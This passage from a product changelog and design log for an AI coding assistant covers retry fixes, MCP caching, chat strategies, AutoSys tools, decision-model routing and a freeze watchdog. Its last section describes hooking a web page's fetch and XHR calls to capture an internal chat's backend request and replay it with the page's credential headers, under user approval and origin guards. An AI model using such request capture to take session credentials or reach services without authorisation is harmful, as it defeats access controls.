  failures into sentences without their codes, and the reset sentence mentioned a "client certificate", which
  `transient.ts`'s PERMANENT read as permanent - so ECONNRESET, connect timeouts, EAI_AGAIN and ECONNREFUSED ended the
  reply on the first try. Codes now stay in brackets (`transportCode`), PERMANENT names only real certificate failures,
  and ENOTFOUND and "Connect Timeout" are transient. `resilience.test.ts` runs undici-shaped errors through both.
  (2) undici's connect timeout is 10 s; Node's `https` (Roo Code's OpenAI client) has none. `CONNECT_TIMEOUT_MS` = 60 s
  on both agents (and the proxy hop), and Happy Eyeballs gets 1 s per address instead of 250 ms. The Node host's
  header deadline went 45 s -> 150 s (it must exceed the connect allowance). **Not verified on the office network.**
- **Fire Code setup export/import** (`apps/sun/native/src/setup.rs`, Settings → Setup). One JSON file
  (`format: fire-code-setup`, version 1): every codebase's name, folder, open chats by name (first chat first), accent,
  keep-awake, hub (url, user, server, folders, kernel, **the token's credential label, never its id or value**) and,
  if ticked, its config.json (which holds only secret references, §15). Import previews first (`ChooseSetupImport`
  -> `setupPreview`, held in `setup_import`), each folder editable with Browse (`PickSetupFolder`), a folder already
  in Fire Code skipped, a hub codebase given a saved credential (matched by label) or a pasted token through
  `hub_credential`; codebases are created `ConfigMode::New` with the file's settings written in when ticked, chats
  numbered 2.. under their names. Conversations, archived chats and branch folders do not travel. `shell.test.ts`
  drives the dialog; the Rust module has its own tests. **Not verified in a running Fire Code window.**

## 12aw. Hub git from any chat, chats that start without waiting, boxes in the flow (VS Code 0.213.0, host 0.188.0, Fire Code 0.86.0)

Reported together, from real use.

- **Pull on a hub codebase said "Open the codebase first"** while its chat worked, until Fire Code restarted. `askHubGit`
  posted only to the *first* chat's page, which `parkIdlePages` unloads after `unloadMinutes` when another chat is on
  screen. `askCodebase` (shell.js) now asks any loaded, ready page of the codebase (idle first - a host refuses hub git
  mid-turn), else loads a running chat's unloaded page and queues the ask in `pendingAsks` (a page with a pending ask is
  not unloaded), else, when `wake`, starts the first chat. The 60 s status refresh and the after-commit refresh pass
  `wake = false`: never wake a codebase or reload a page for a badge. "Write with agent" uses it too.
  `shell.test.ts` "git on the hub" drives the real Pull button; all three fail on the old function (checked).
- **A chat took minutes to answer after a crash or a sleep.** Each chat is its own host, and its first turn (and the
  crash resume, which awaited `mcpStarted`) waited for **every** MCP server to start and list its tools. Servers are
  children of the host that talks to them, so they are not shared; what they offer is: `mcp/toolCache.ts`,
  `<codebaseDir ?? storageDir>/mcp-tools.json`, written whole (re-read and merged) after every live `tools/list`,
  keyed by server name and used only while `connectionSignature` matches. `McpRegistry.configure` primes a server's
  tools from it (`fromCache`); a call to a primed tool waits for `liveConnection`. `ensureReady(45 s)` starts every
  server and waits only for those with no tools yet, and never longer than 45 s - the turn and the resume use it; a
  primed server that then fails has its remembered tools withdrawn. **`connectServer` is single-flight now**: the
  panel-open start and a message's own check each used to start the same server when they overlapped.
  The warm-up and every MCP connect log `[startup] … ready after Ns` when slow, so the next report names the part.
  Python was read and is not the cost (approved tools load from `.registry.json` with no worker; `uv --version` and a
  stat). `mcp/toolCache.test.ts` runs a real slow server through two registries on one cache file.
  **Not measured at the office** - the cause was found by reading; the `[startup]` lines are there to confirm it.
- **Boxes as steps of the flow** (asked for: connect a box to an agent or another box; "normal boxes" whose agents all
  complete before the flow moves on). `StrategyGroup.kind`: `parallel` (absent = parallel, every box saved before) or
  `together` (done in their own order). An edge's `from`/`to` may be a group id. `strategyOrder` orders boxes as one
  unit (`orderBy` over units, then each box's members by its internal edges); `describeStrategy` introduces each box
  with what it waits for and says where the flow goes once every step inside has answered. Contracts on a box end are
  told to every member (`targetName`); `requires` on an edge *from* a box are folded into the contract, not checked -
  no single answer holds them all. Problems: a back-and-forth touching a box, a box joined to its own member, a
  connected empty box; a role twice is a problem only in a parallel box. `set_strategy_contracts` names a box by its
  label. The window: a dot on each box's right edge, Connect to... on a selected box, a drop on a box connects to it
  (smallest box under the pointer), and the box kind is switched on the right. `strategy/boxes.test.ts`.
- **Step instructions take `@`** (`ui/MentionTextarea.tsx`, the composer's picker for any transport - it asks
  `requestMentionCandidates` and listens for its own query's answer). In `consultAgent` the strategy notes are run
  through `resolveMentions` + `attachMentions` when they contain `@` - the chat's own confinement, deny list and
  sibling codebases. **Not verified in a real webview.**

## 12ax. A strategy stays with its chat (VS Code 0.214.0, host 0.189.0, Fire Code 0.87.0, JetBrains 0.4.70)

Asked for: every new topic in a chat follows its strategy; the strategy is selected again after a handoff; different
chats keep different strategies, persisted; a new chat starts with none (since reversed for "+" - see §12az).

- **The reload path never restored steering.** `restoreActiveTaskOnLoad` put back the conversation only, so a window
  reload, a Fire Code chat waking from sleep and a restart after a crash all lost the plan **and** the strategy -
  only opening from History (`openTask`) restored them. Both now go through `adoptSteering` + `postSteering`.
- **An empty chat's choice was not saved**: `persistActiveTask` returns early for an empty conversation, so a
  strategy chosen before the first message (or carried in by a handoff before its first save) died with a reload.
  `agent/chatSteering.ts` keeps it in `<storageDir>/pending-chat/<workspace digest>.json` (written whole, read
  back through `strategySchema`), removed by the first task save and by `startNewTask`; never by a scheduled run's
  set-aside conversation (`backgroundRun`). In Fire Code `storageDir` is the chat's own folder, so each chat has its own.
- **A new topic is a new run of the strategy.** The prompt says the strategy applies to every request, including a new
  topic after an earlier one is finished, with a new `update_plan` each time. Loops were counted for the whole chat, so
  the second topic would have found the first one's rounds used up and been refused: `applyPlan` resets
  `strategyProgress` when `startsNewWork` (`agent/checkpoints.ts`) says the plan is new work - no plan before, every
  old step done, or no old step kept. A revision keeps the count (editing a plan must not hand out fresh rounds). The
  exchange log is kept.
- Handoff already carried the strategy (§12ar); unchanged. `apps/host/src/strategyPerChat.test.ts` restarts a real
  host on one data folder through every case above and fails on the old restore (checked); `agent/newWork.test.ts`.
- **`done` is posted before the turn is saved**, so the finished chat's late save cleared the strategy a new chat had just written
  (VS Code 0.284.0). Writes to the pending file go through `inSteeringOrder`, a save clears it only while its own task is still open, and
  `dispose` stops `persistSoon`. A test that closes a host right after `done` must wait for the save.

## 12ay. Custom roles in a strategy, lean main context, startup bar, automatic handoff, no step limit (VS Code 0.215.0, host 0.190.0, Fire Code 0.88.0)

Reported and asked for together.

- **`ask_agent` refused every custom role.** It checked `isAgentRole(role)` with no definitions - the five built-ins -
  before looking at the team, which does include custom roles. It now finds the role in the team by id **or name**
  (case, spaces, `_`/`-` folded), and lists the team's roles when one is unknown. The strategy text names a custom
  role's id beside its name (`askAs`), since the model was handed the display name and `ask_agent` takes the id.
- **Under a strategy, hand-overs go specialist to specialist** (asked for: specialists keep their own context, and
  the main chat must not fill up). `handOverSources` (strategy.ts): every step connected into this one, a box's steps
  for a box source, and the other side of a back-and-forth. `consultAgent` attaches their latest full answers
  (`strategyAnswers`, this topic only - `strategyTopicSince`, reset with the loops; capped 24,000 characters) and asks
  for a "Summary for the main agent" (`SUMMARY_REQUEST`). The main agent gets `answerForMain`: that section, the
  whole answer when short (≤2,500), else the start - each with a pointer to `strategy_history`. Contract checks and
  loop verdicts still read the full answer; the exchange log keeps 4,000 characters as before. The prompt tells the
  main agent not to paste earlier answers. `strategyEndToEnd.test.ts` checks the tester receives the programmer's
  answer directly.
- **Startup bar** (`ui/StartupProgress.tsx`, message `startupProgress`, asked on mount with `requestStartupProgress`):
  the warm-up's parts by name (`trackStartup` inside `timed`) and each MCP server still `connecting` with no
  remembered tools (`mcpStartingSince`), each with its start time; deduplicated before posting; empty hides it.
- **Hand off automatically** (`autoHandoff`, beside Compact automatically in the token bar; one unticks the other).
  `RunAgentTurnOptions.onContextFull`: with `autoCompact` off, the loop checks the size before each request (on size
  alone - `minimumToCompact: 0`, a handoff needs no older stretch to summarise) and on an overflow refusal, calls it and
  ends the turn quietly; `startUserTurn` then runs `handleHandoff`, whose new chat carries on. Passed only when the chat
  already holds an earlier user message, so a chat full on its first message (a handoff's opening, one huge paste)
  cannot hand off for ever. Never for scheduled runs.
- **No step limit** (`unlimitedSteps`, Settings → Approvals): `maxIterations: Infinity` for chat turns only - a scheduled
  run keeps `maxIterations`. The three-consecutive-failures stop and Stop still end a turn. Personal on a shared server.
- `autoHandoff` and `unlimitedSteps` are top-level user settings, shared with `autoCompact` in the export section.
  Tests: `tools/askAgent.test.ts` (custom roles), `strategy/boxes.test.ts` (hand-overs, summaries),
  `agent/autoHandoff.test.ts`, `handoff.test.ts` (automatic handoff and the startup messages on a running host),
  `StartupProgress.test.tsx`, `host/unlimitedSteps.test.ts`. **Not verified in a running VS Code or Fire Code window.**

## 12az. A start that took four and a half minutes (VS Code 0.216.0, host 0.191.0, Fire Code 0.89.0)

Reported right after the startup bar shipped: "Skills" and "Python tools" on it for 4 min 30 s - real (they finished
then), not a stale bar, and the first reply had been waiting on both all along (the earlier "90 seconds" reports).
Cause **not yet confirmed**; this release makes it visible, survivable and less likely:

- **The bar names the step**: `loadSkills` and `loadRegistries` take an `onFolder(dir, tookMs?)` callback, and
  `PythonManager` an `onProgress(step, tookMs?)` (checking for uv, finding an interpreter, the virtual environment,
  reading tools in a folder). `startupStep` shows it after the part's name; `noteSlowStep` logs any step over 2 s as
  `[startup] … took Ns` - the next report names the folder.
- **A reply no longer waits for minutes**: `boundedWait` - 20 s for skills, 45 s for tools (MCP's own `ensureReady`
  allowance). Past that the turn goes ahead with what has loaded and logs it; the rest is there for the next message.
- **Leading suspect, mitigated**: libuv's thread pool (4 threads, shared by every async file read, `dns.lookup` and
  some crypto). One slow or unreachable network path - a disconnected mapped drive, a slow share, a slow DNS name - can
  hold all four, and plain file reads then finish together minutes later, which is what was seen. `UV_THREADPOOL_SIZE`
  is set to 32 by Fire Code when it starts each chat's Node (`host.rs`, kept if already set) and at the top of the host's
  `main()`. **The VS Code extension host cannot be changed this way** (its pool is in use before activation).
- **"+" keeps the strategy** (reported: "clicking + didnt carry the selected strategy"; asked and chosen over a
  default-strategy setting). This **reverses §12ax's "a new chat starts with none"**: a chat with no strategy still gives
  one with none. In-process (`newTask`): the bridge re-applies the chat's strategy after `startNewTask` (fresh loops).
  Fire Code's + is a new process: `newBlankChat` (shell.js) asks the tab being left `ask: 'shareStrategy'`; its page
  requests `strategies` from its host and posts `carryStrategy` back; the next `select` of a tab new to that codebase is
  the target, and `pendingAsks` delivers `ask: 'useStrategy'` with the whole strategy (its chat-agreed contracts too)
  once that page is ready. `useStrategy` accepts `strategy`, validated by `strategySchema`. Archived chats reopened from
  the + menu keep their own. `shell.test.ts` "a new chat from +", `strategyPerChat.test.ts`.
  **Fixed in 0.217.0**: the first version cleared the chat, then applied the strategy in a second awaited step, so a
  chat opened from History in between had its strategy progress overwritten. `startNewTask({ keepStrategy })` now
  takes it in the same synchronous step that clears. Found by `strategyEndToEnd.test.ts` under load, whose wait for the
  reopened chat now matches that chat's update by its exchanges (the new chat posts a strategy update of its own).

## 12ba. AutoSys timing: run time, ETA, usual start, predecessors (VS Code 0.217.0, host 0.192.0, Fire Code 0.90.0)

Asked for: a job's average run time; an ETA, in local time, for one running now; the normal start time of a job with no
start time that a dependency starts; and every predecessor recursively to the topmost job, with statuses - "it needs to
use the job definitions". Three read tools in `atlassian/autosys.ts`, the arithmetic pure in `atlassian/autosysInsight.ts`.

- **`autosys_run_stats`**: `runDurations` (successful runs; every finished run only when none succeeded, and says so),
  `durationStats` (median as "typical", mean, min, max, p10/p90). Running now: `etaFor` - expected at start + median,
  latest at start + p90, `overrun` past p90. Times through `localTime` with the zone named once (`localZone`).
- **`autosys_usual_start`**: observed - `timeOfDayStats` over `ownStarts` (no retries; manual starts left out via
  `classifyRuns` when event history exists), a circular mean then median and 10th/90th percentile offsets, so 23:55 and
  00:05 average to midnight. From the definitions - `expectedStartFromDefinitions`: a job with start times starts at
  its first one; a box member with its box; a condition-started job when the last of its `s`/`d` predecessors is
  expected to finish (their start + median run time), recursively; minutes may exceed 1440 for a chain past midnight;
  a missing link is named, never guessed.
- **`autosys_predecessors`**: `tracePredecessors` - breadth-first over definitions (`condition` references and
  `box_name`), every reference met or not, each job read once (`predecessorSource` caches definitions and statuses),
  so diamonds and cycles end; limits `maxJobs` 200, `maxDepth` 30, and the cut is said. Another instance (`JOB^INS`) is
  named, not followed. `describeTrace`: each job once in full, repeats pointing back, then the topmost jobs, failures
  and every unmet wait. `eta: true` adds an ETA for predecessors running now.
- **Not verified against a live AutoSys** - against a stand-in with a three-level chain (`autosysInsight.test.ts`).
  Run history and event history come from `paths.runHistory` / `paths.eventHistory`; where a server has none, the
  tools say so and which key to set.

## 12bb. Skills and tools read in one go, suggestions while typing, definitions however shaped (VS Code 0.218.0, host 0.193.0, Fire Code 0.91.0, fire-fs 1.4.0)

- **Loading skills and Python tools took 1.5 minutes at the office** from the bucket mirror folders ("please
  leverage the power of rust"). The loaders read one file at a time (and both copies again for `sameFile` when a name
  is in two folders), every turn, and each open waits on the machine's scanner. `library/snapshot.ts`:
  `LibraryReader.snapshot(roots)` lists every folder and reads every wanted file at once - `fire-fs library`
  (`library.rs`, rayon pool of 32, `*.md` and `*/SKILL.md` in skills folders, `*.py` and `.registry.json` in tools
  folders, 4 MB cap) where the helper has it, else Node with 24 lanes - and keeps text by mtime+size, so a file not
  changed since the last snapshot is not read again (`known` sent to the helper). `loadSkills` and `loadRegistries`
  take a `LibraryFs` (default `diskLibraryFs`); anything outside the snapshot falls through to the disk, so what they
  load is unchanged (`snapshot.test.ts` compares both, through the real helper too). An older helper ("Unknown
  operation") switches to Node once. **Not measured at the office.**
- **Suggestions while typing** (`composerCompletion`, user-scope personal setting, off; Settings → Appearance), asked
  for with "Tab for one word, Ctrl+Space for the whole sentence". `agent/typeAhead.ts`: the prompt (typed text and the
  last four user/assistant messages, never tool output) and `cleanSuggestion` (repeat removed, one line, 120 chars,
  whole word). The bridge's `suggestCompletion` answers `requestCompletion` with `completion`; a newer request aborts
  the last, 8 s cap, the stream stopped at the first newline, failures are silent. UI `completions.ts` (`completeWith`,
  the `stagedFiles` pattern; only the newest request is answered) and the composer: 500 ms after typing stops, caret at
  the end, 6+ characters, no picker open. Tab = `nextWord`, Ctrl+Space or Right arrow at the end = all, Esc hides;
  `remainingSuggestion` keeps the rest while the typing matches it. **The grey text is drawn in a layer behind the
  textarea** after a transparent copy of the text - the textarea's own text stays real, so the lesson from the
  mention-highlight layer (hidden glyphs, misplaced caret) does not apply; a layer out of step only misplaces the grey.
  `ComposerSuggestion.test.tsx`. **Not seen in a real webview.**
- **AutoSys definitions however the server shapes them** (reported: dependencies empty for a job that has some).
  `definitionCondition` / `definitionBox` (autosys.ts): any key spelling (case, `_`, `-` ignored, aliases), one nested
  object, or a `condition:` / `box_name:` line in a JIL text field. Used by `autosys_dependencies` (both directions),
  `autosys_usual_start`, and `tracePredecessors` through `PredecessorSource.condition`/`box`. A root job with no
  condition, box or start time gets `noDependencyFieldsNote` - the field names the server returned - instead of a
  silent "no dependencies". **The office server's actual shape is still unknown**; the note is there to show it.

## 12bc. Decision models: D3 (VS Code 0.219.0-0.220.0, host 0.194.0-0.195.0, Fire Code 0.92.0-0.93.0, fire-fs 1.5.0)

Asked for over several messages: D3 (vLLM Semantic Router's decision model - text, JSON and images in, calibrated
probabilities for Choice / Yes-No / Score out) set up as an OpenAI-compatible provider profile; Agent team mode
"powered by it when available" rather than a new mode; **everything only when a decision model is set up**; and,
building it, "make sure we dont disturb any existing workings".

- **`decision/decide.ts`**: `decide(model, question)` - one request through the one HttpClient (invariant 2), the
  profile's own auth strategy kept beside the observers' (`observerStrategy`, so the chat's one-slot token cache is
  never evicted). **D3's own API first** (learned from the vllm-sr/d3 model card and the vLLM recipe when the user said
  "search about it internet"; the first build guessed chat completions, which D3 does not serve): `POST <base>/systemone`,
  `{ model, state, questions: { q: { type: choice|noul|score, instructions, criteria } }, images }` ->
  `structured_decision` with `answers.q.probabilities` per option (`noul` = probability of yes). `systemOneRequest`
  gives choice options readable keys (`optionKeys`, mapped back to our ids) with their descriptions as `criteria`;
  scores use `SCORE_LEVELS` (five named levels) and read the expected level as 0-1. `readSystemOne` also takes the
  answer wrapped under `data`/`result` (a gateway). **`decisionModel.endpoint`** (the user: "endpoints may be
  different in my office", "it will come under open ai compatible provider"): blank = `/systemone`, then on 404/405
  chat completions, remembered per base URL (`CHAT_ONLY`); a path = D3's API there, no fallback; `chat` = chat
  completions only. `decisionEndpointProblem` keeps it a path on the profile's base URL (never another host).
  The chat-completions path: `temperature: 0`, `max_tokens: 32`, `logprobs: true, top_logprobs: 20` (dropped and
  remembered per base URL when a gateway 4xx-es naming it), options lettered A-Z; `readDecision` takes probabilities
  from JSON beside `choices` (a router's own fields), JSON in the reply (several shapes, see the file), or token
  log-probabilities on the first answer token (both OpenAI shapes; "10" split over two tokens handled for scores).
  **A bare answer is `ok: false`** - a threshold over a number nobody produced would be a guess presented as
  calibrated. Never throws; 10 s cap.
- **Config `decisionModel`** (`profileId`, `routing`, `routeThreshold` 0.75, `judgeLoops`, `loopThreshold` 0.8):
  user-scope only (a repository naming it would choose who handles every message), shared with the Agents section.
  Only OpenAI-wire profiles are offered or used.
- **Agent team routing** (`decision/route.ts`, `routeMessage` in the bridge): a Choice between the main assistant
  (`@main`, never a role id) and every available specialist, from the message and the last two chat messages. A pick at
  the threshold reaches the main assistant **the way `#role` does** (`describeRoute` beside `describeDirectedRoles`):
  consult it with `ask_agent` - so approvals, read-only roles and the specialist's own process are untouched; the
  decision model chooses who and grants nothing. Skipped for `#role` messages, under a strategy, and scheduled runs.
  `decisionRoute` -> `DecisionRouteNote` above the message box ("Sent to Tester · 0.91", **Answer it yourself** queues
  an ordinary message); a failed decision posts a one-line note and routes nothing. The header says "decisions by
  <label>" in Agent team (`settings.decisionLabel`).
- **Strategy loops** (`judgeLoops`): after the judging role answers a two-way edge with an `until`, a Yes/No question
  over the work handed in and the review. `loopVerdict`: met at the threshold, not met at its mirror, otherwise
  undefined. `afterConsult` takes the verdicts as an optional last argument and uses `readVerdict` where there is none,
  so without a decision model it is byte-for-byte the old behaviour.
- **Audit**: an `ObservedEvent` kind `decision` (purpose, question, outcome, probabilities) on every call;
  `read_audit_log` renders it. Rust's observer takes events as JSON values, so it needed nothing.
- **Settings → Agents → Decision model** (`settings/DecisionModelSection.tsx`, self-contained over the transport):
  only the profile picker until one is chosen; then the two switches with thresholds and **Test decision model**, which
  asks a yes/no and a choice sample and shows the source, probabilities and the raw answer.
- Tests: `decision/decide.test.ts` (every shape, the logprobs retry, routing rules, loop verdicts), the host's
  `decisionModel.test.ts` (a loopback D3 answering with logprobs: routed, below threshold, **no decision model = no
  request and an unchanged message**, no probabilities = note and no route, Test button),
  `DecisionModelSection.test.tsx`. **Not verified against a real D3** - the first thing to do there is press Test.
- **The rest of the design, built next ("please implement the pending ones too")**, each with its own switch under
  `decisionModel` (on unless false) and nothing without a profile:
  - **Anti Hallucinator first pass** (`decision/firstPass.ts`, `ObserverHub.toGuard`, `firstPass`/`firstPassThreshold`
    0.85): at each step end (toolResult, assistant, turnEnd) a noul "grounded and on the request?". Sure: the event is
    sent to the guard with `quiet: true` - kept in its context - and Rust's `due()` (observer.rs, fire-fs 1.5.0) does not
    review on a quiet last event, so it is reviewed with the next step that needs it. Never skips sending; an older
    helper ignores `quiet` and reviews as before. `decision` events are not sent to the guard. Kept in order by a chain.
  - **Decision steps** (`StrategyNode.decides`, `decisionQuestion`; `branchChoice`; `chooseBranch` in the bridge): a
    property on an ordinary step, not a new node kind, so nothing else in strategies changes. After that role answers,
    a choice over its one-way outgoing edges (label = target, description = edge label); the main agent is told "go
    there next", or to choose when unsure. `describeStrategy` adds a line only for such a step. Offered in the window
    only when `strategies.decisionModel` is true (or the step already decides).
  - **Hand-over scores** (`scoreHandOvers`, `decision/more.ts`): for each edge out of the role with a `contract`, a
    score; below 0.4 the specialist is asked once more and the main agent told.
  - **Role suggestions** (`suggestRoles`): Agent team, no strategy - asked alongside `consultAgentNow` (no waiting),
    appended as advice when another role is at the route threshold. `turnModeId` records the turn's mode.
  - **New topics** (`newTopics`): `applyPlan` also asks a noul when `startsNewWork` says no; it only adds fresh starts.
  - **Monitoring triage** (`triageAlerts`): Fire Code's `maybe_notify` asks the executor `kind: 'triage'` (only when it
    is already running) for an alert that got worse; `Pending::Triage` (20 s), then `announce` with
    `monitor::triaged_mode`: >= 0.8 at least Urgent, <= 0.2 at most Silent but never for red; no answer = as set. The
    notification says what it thought. The context carries the first ten alerts with their rows, read from the saved
    check (`store.result`) only then - rows are never held in memory.
  - **Skill and tool for each request** (asked for: "right skill to choose and right tool to choose", then "in any mode
    if user enabled it" and "if it is selected under a chat, it should be carried to any new session in that chat"):
    **a per-chat choice**, not a setting - `chatPicks: SkillToolPicks` (`skills` | `tools` | `both`; then asked for:
    "choosing the right skill is enough at some times"), saved on the Task and the pending file (`skillToolPicks`),
    restored by `adoptSteering`, kept by `startNewTask({ keepPicks })` from "+" and the handoff, and carried to a new
    Fire Code tab with the strategy (`carryPicks` / `picks` on `useStrategy`, shell.js `deliverCarry` hands it over even
    with no strategy). Header "Picks" select only with a decision model. The question is `withRecentChat` (the two
    messages before, as routing has) so a follow-up has its context. Messages
    `setChatSkillToolPicks`, `requestChatSkillToolPicks`, `chatSkillToolPicks`. Capped at 4 s (`SUGGEST_TIMEOUT_MS`)
    before the reply. `suggestThreshold` 0.25 stays global. `suggestSkillsAndTools` asks two choice questions at once - non-`always` skills, and
    the turn's tools minus the loop's control tools - each with `@nothing` as an option; picks at the threshold (at
    most three) are appended to the request (`describeSuggestions`: the skill file to read; for a dispatch-only tool,
    search_docs then call_tool). Advice in the message, never in the tool block or prefix (section 12); not for schedules.
  - Handoff and compaction triggers were **not** given to it: they are about a measured token count, not a judgement.
- **Found while testing this: specialists lost their context.** `agentBriefingTools` was set by every
  `currentToolRegistry` call, and a dozen run for other reasons with the dispatcher off; a specialist's briefing then
  differed between two questions of one turn, `roleProcessFor`'s key changed, and its process - and everything it had
  been told - was replaced. It is now set only from the turn's `fullRegistry`. Caught by `strategyEndToEnd.test.ts`
  (the Rust-process case) once the timing shifted; it was live in real use.
- **The startup bar shortens paths** (`host/startupPaths.ts`, reported: long temp paths of the bucket folders took the
  room above the message box): a path shows as its last two parts; the whole line is the hover (`full` on each
  `startupProgress` entry) and the log keeps full paths.

## 12bc2. Decision model and reranker set up from documentation; a freeze watchdog (VS Code 0.266.0, host 0.246.0, Fire Code 0.145.0, Fire Open Code 0.3.21)

Reported: the decision model (`vllm-sr-d3`) answered HTTP 422; asked for the assistant to set it up from internal
documentation, and the same for the reranker; a Reranker section beside the decision model; and Fire Code sometimes
freezing whole.

- **D3 as documented** (decision.vllm-sr.ai / app.vllm-sr.ai docs, the d3-edge vLLM recipe): `POST /v1/systemone` from the
  server's root, `{model, state, questions: {id: {type, instructions, criteria}}}`, answers at `answers.<id>` - choice
  `probabilities` by key, noul `noul` (P yes), score `probabilities` keyed **"0".."n"** (we read only names before: every
  score failed). Automatic now asks `/systemone` on a base URL ending in /v1, else `/v1/systemone` then `/systemone`
  (`SYSTEMONE_AT` remembers). Errors carry `serverSays` (providers/requestFormat.ts: message/detail/reason/loc). The
  office 422's real cause is still unknown; the message now names it.
- **Formats as data** (`providers/requestFormat.ts`): a body template - a string exactly `{{name}}` is replaced by the
  value whatever its type, inside text as text, an unknown name is an error - and dotted response paths (a `data`/
  `result` wrapper tried). `decisionModel.format` (`DecisionFormat`: path, body, yesnoBody, scoreBody,
  response.probabilities|yes) and `reranker.format` (`RerankFormat`: path, body, response.scores|results+index+score);
  each wins over endpoint/exactUrl with no fallback. Paths are on the profile's own base URL only.
  **Item shapes are the assistant's too** (VS Code 0.268.0; reported: choice and score failed on a server wanting
  choices `[{value, description}]` and levels `[{label, description}]`): `{"$each": list, "as": item}` and
  `{"$object": list, "key", "value"}`, the item's fields as placeholders plus `item`/`index`; `checkTemplate` with a
  `TemplateScope` (lists name their item fields) checks before sending. Decision lists `choices` (per question kind) and
  `score_levels`; a list-of-objects answer is read by `response.key`/`response.probability` or the usual names. Data only,
  never code.
- **Tools** (`tools/modelSetup.ts`): `test_decision_model_format` / `test_reranker_format` are `read` (only the profile's
  own host; nothing saved), so the agent iterates without an approval per try; `setup_decision_model` / `setup_reranker`
  are `edit`, `ALWAYS_ASK_TOOLS`, `NEVER_AVAILABLE_TO_SCHEDULES`, re-run the live test at save time and refuse on any
  failure; they may also choose the profile and model. Offload family "Decision model and reranker setup"; absent with
  `--server`. Bodies arrive as JSON text. The test samples are shared with the panels' Test buttons
  (`runDecisionSamples`, `RERANK_SAMPLE`; a score sample was added). **A panel save keeps a saved format** unless it sends
  `clearFormat` (the whole-block-replace bug shape); panels show it with **Forget it**.
- **Reranker alone makes Picks** (`suggestSkillsAndTools`): no decision model → the best two skills and tools scoring at
  least `reranker.pickScore` (0.5), labelled [Reranker]. `settings.picksBy` (decision label, else "<reranker> (reranker)")
  decides whether the header's Picks shows. `RerankerSection` also renders under Agents (`panelId`).
- **Freeze watchdog** (`apps/sun/native/src/freeze.rs`): the event loop wraps every event in `Busy::begin(event_label)`,
  long work names steps with `freeze::step` (the 3-second tick's parts); a thread writes `freezes/freeze-<ms>.log` + a
  minidump (dbghelp `MiniDumpWriteDump`, declared directly) after `STALL` (8 s), and a flood log when short pieces filled
  8.5 s of 10; skipped while a #32770 dialog of ours is open; the page gets a notice when it answers again; newest ten
  kept. **Release builds are stripped, so the dump's stacks have no names** - the log's step label is the evidence.
- **Split per seat** (VS Code 0.275.0, asked for: the decision model's format, worked out on one machine, exported alone):
  sections `decisionModel`, `reranker`, `visionModel`, `speechModel` replace `modelSeats`, each `carriesProfiles` (`profile`
  on all four blocks), the export naming `model` explicitly. Import offers `seatChoices` (the carried provider, or the
  importer's own - OpenAI-wire only where `seatWire` says) and `applyImport`'s `seatProviders` keeps the model name and
  drops the carried profile. **Found with it**: `handleImportConfig` never saved `profiles` for a carried provider, so the
  imported seat pointed at nothing. The paragraph below is the original.
- **Export and import in the seat's own panel** (VS Code 0.278.0): `requestShareSections` / `previewImport` take `only`, the
  host answers with those sections tagged `only` (`onlyScope`), App's chooser ignores tagged answers and `SeatShare.tsx`
  shows them in the Decision model / Reranker panel. The chooser has Select all / Select none.
- **Export and Import had never worked without a dialog** (VS Code 0.280.0, host 0.260.0, Fire Code 0.168.0; reported: "not
  working under provider tab and ... decision model section"). The Node host's `showOpenDialog`/`showSaveDialog` answer
  undefined, so in Fire Code, Fire Open Code, JetBrains and a browser both buttons silently did nothing. The host now says
  `filesInPage` (`ui.savesFiles !== true`); the page reads the file (`settings/shareFiles.ts` `pickTextFile`) and sends
  `content` with `previewImport` and again with `importConfig`; an export comes back as `exportFile` (`only` echoed for a
  seat panel's) and the page saves it through `SaveFileContext` (Fire Code's Save dialog, a download). **Any new
  file-choosing feature on the Node host needs the same: never rely on `ui.show*Dialog` there.** The vision and speech
  panels got `SeatShare` too. `apps/host/src/seatShare.test.ts` drives it on a running host.
- **Exported with its providers** (VS Code 0.267.0): share section `modelSeats` ("Decision model and reranker") owns
  `decisionModel` and `reranker` (moved out of Agents and Search) and has `carriesProfiles`: the export adds each block's
  profile as `profile` (schema field, export-only), and an import upserts it into `profiles` by id - never the whole
  Providers section - and removes it. Keys never travel; `secretRefsFor` names them.
- **Slow starts said on screen** (`agent/turnTiming.ts`, message `turnTiming`): the send path marks its steps, the first
  request and first output are noted, and a reply that took 15 s+ to start gets a line - Light Code's slow steps versus
  the model's server. Asked for because the office's logs cannot be sent.
- **Branch git off the window thread** (ListBranches, NewBranchChat, CheckBranch, CloseBranch → threads,
  `UserEvent::BranchReady`/`BranchClosed`): `git worktree add/remove` on a large repository froze the window for
  minutes. The dialog stays open until `select` (or `branchFailed`). **Rule: no process start or network or share I/O on
  the window thread** - check new commands against it. Not proven to be the office freeze; the watchdog will say.

## 12bd. Consulting the organisation's web chat through Chrome (VS Code 0.222.0, host 0.197.0, Fire Code 0.95.0)

Asked for: Gemini is offered at the office only in a web chat ("not as a coding assistant api or through open ai
compatible provider"), so consult it through Chrome's MCP server - method 2 of three put to the user (drive the page;
**replay the page's own backend request from inside the page**; ask for API access). Then, firmly: "it shouldnt go
outside [the organisation] at any stage ... i dont want agent to go rougue to get gemini from outside office", "backend address it
finds, user should approve it ... and only that backend address should be used", and "available only when chrome mcp is
setup". `packages/core/src/webchat/`.

- **The capture** (`capture.ts`, `inpage.ts` `watchScript`/`readCaptureScript`): a unique phrase; the page's fetch, XHR
  and WebSocket.send are wrapped (in the page, via the MCP server's `evaluate_script`) to record the request whose body
  holds it, with its reply. `candidatesFrom` refuses any request to another origin, turns the body into a template
  (`QUESTION_PLACEHOLDER`, written in as JSON-escaped, form-encoded or raw), keeps credential headers **by name only**
  (`splitHeaders` - values are taken from the page's latest request at ask time, never stored), and finds the answer
  (`answer.ts`: longest text of a JSON reply, or the delta/cumulative text of server-sent events). Nothing is saved until
  the user presses **Use this** on the shown backend address (`confirmWebChatCapture`). WebSocket chats are refused.
- **The setup** is one file per Windows user (`<personalDir>/web-chat.json`), shared by every chat, codebase and host on
  the machine; absent with `--server` (no personal folder), so the tool is too.
- **The rules** (`guard.ts`), checked before every consultation and at capture: the Chrome server is a local command, not
  a URL server, has `--no-usage-statistics` and `--no-performance-crux`, and attaches only to a
  loopback Chrome; **npx is allowed** (the user: "npx downloads from internal artifactory of npm setup") only with a
  pinned version (`isPinned`, never `@latest`); `npm config get registry` (run by the bridge, cached ten minutes) is
  shown in the panel, not judged - other package runners are refused. The server's command line is read as the shell
  reads it (`commandWords` over command + args joined), since the MCP form keeps one argument per line and arguments typed
  on one line arrive as one string (reported: flags "already included" and still reported missing). **There is no address-range rule** (one refused hosts resolving to public IPs; removed at the user's request
  because the office's internal sites resolve to a range that looks public - "the web chat is going to work only in the link I approve"):
